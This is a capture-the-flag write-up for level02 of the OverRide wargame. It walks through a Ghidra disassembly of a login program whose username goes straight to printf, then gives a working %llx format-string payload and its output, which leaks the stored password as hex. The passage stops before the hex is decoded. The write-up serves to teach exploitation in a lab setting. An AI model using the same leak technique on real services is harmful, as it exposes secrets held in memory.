# Application behaviour
Application on this level takes two inputs when not having rightr input it prints the first input and message.

``` bash
level02@OverRide:~$ ./level02 
===== [ Secure Access System v1.0 ] =====
/***************************************\
| You must login to access this system. |
\**************************************/
--[ Username: admin
--[ Password: pass
*****************************************
admin does not have access!
```

# Disassembly analysis
We get code disassembly with Ghidra
## Local variables
We can see we have a bunch of local varabiles that will be allocated on the stack.
``` C
undefined8 main(void)
{
  int iVar1;
  size_t sVar2;
  long lVar3;
  char *pcVar4;
  char local_118 [112];
  char local_a8 [48];
  char local_78 [100];
  int local_14;
  FILE *local_10;
...
```
## Reading pass folder

We see that content is read into `local_a8`:
``` C
...
  local_10 = fopen("/home/users/level03/.pass","r");
  if (local_10 == (FILE *)0x0) {
    fwrite("ERROR: failed to open password file\n",1,0x24,stderr);
                    /* WARNING: Subroutine does not return */
    exit(1);
  }
  sVar2 = fread(local_a8,1,0x29,local_10);
  local_14 = (int)sVar2;
  sVar2 = strcspn(local_a8,"\n");
  local_a8[sVar2] = '\0';
  if (local_14 != 0x29) {
    fwrite("ERROR: failed to read password file\n",1,0x24,stderr);
    fwrite("ERROR: failed to read password file\n",1,0x24,stderr);
                    /* WARNING: Subroutine does not return */
    exit(1);
  }
...
```
## Un-formated printf
There is unformated printf of `local_78` which is where we input The Username which we can use to print the stack.
``` C
...
  printf("--[ Username: ");
  fgets(local_78,100,stdin);
  sVar2 = strcspn(local_78,"\n");
  local_78[sVar2] = '\0';
  printf("--[ Password: ");
  fgets(local_118,100,stdin);
  sVar2 = strcspn(local_118,"\n");
  local_118[sVar2] = '\0';
  puts("*****************************************");
  iVar1 = strncmp(local_a8,local_118,0x29);
  if (iVar1 == 0) {
    printf("Greetings, %s!\n",local_78);
    system("/bin/sh");
    return 0;
  }
  printf(local_78);
...
```

# Exploit
Since the first input is printed using `printf` with no formating and the variable that holds the content of `.pass` file is above varible that is printed by printf on a stack we can use foramting tags of `printf` to print the stack and eventually get to location of the file content. We need to keep in mind that Username only accepts 100 chars.

To print maximum amount of stack with the least input chars we use tag `%llx`.

``` bash
level02@OverRide:~$ ./level02 
===== [ Secure Access System v1.0 ] =====
/***************************************\
| You must login to access this system. |
\**************************************/
--[ Username: %llx%llx%llx%llx%llx%llx%llx%llx%llx%llx%llx%llx%llx%llx%llx%llx%llx%llx%llx%llx%llx%llx%llx%llx
--[ Password: 
*****************************************
7fffffffe500002a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a7fffffffe6f81f7ff9a080000000000001000000000756e50523437684845414a3561733951377a7143574e6758 does not have access!
```
In the output we can find `756e50523437684845414a3561733951377a7143574e6758` which seems like possible string of printable chars. so we transfare it to ASCII.

`

